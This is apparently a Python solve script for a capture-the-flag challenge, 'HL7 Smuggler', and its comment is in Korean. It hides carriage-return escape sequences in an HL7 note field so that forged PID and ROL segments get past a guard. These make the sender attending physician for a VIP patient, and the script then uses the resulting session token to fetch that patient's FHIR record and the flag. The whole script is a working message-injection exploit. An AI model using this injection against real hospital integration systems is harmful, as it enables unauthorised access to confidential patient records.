r"""HL7 Smuggler solve: NTE-3 안의 HL7 escape(\X0D\)가 가드 통과 후 디코드되어 PID/ROL 세그먼트로 펼쳐진다."""
import sys, re, json, urllib.request
sys.stdout.reconfigure(encoding="utf-8")
from mllp import send, adt
inj = (r"note\X0D\PID\F\2\F\\F\vip-001\S\\S\\S\MRN\F\\F\Vance\S\Eleanor"
       r"\X0D\ROL\F\2\F\AD\F\ATTENDING\S\Attending Physician\F\House\S\Gregory")
ack = send(adt("pat-100^^^MRN", nte=inj, ctrl="SOLVE1"))
print(ack)
tok = re.search(r"session=([0-9a-f]+)", ack).group(1)
req = urllib.request.Request("https://medbridge.ctf.schlisa.org/fhir/Patient/vip-001",
                             headers={"X-MedBridge-Session": tok})
body = urllib.request.urlopen(req, timeout=15).read().decode()
print(body)
print(re.findall(r"LISATHON\{[^}]*\}", body))
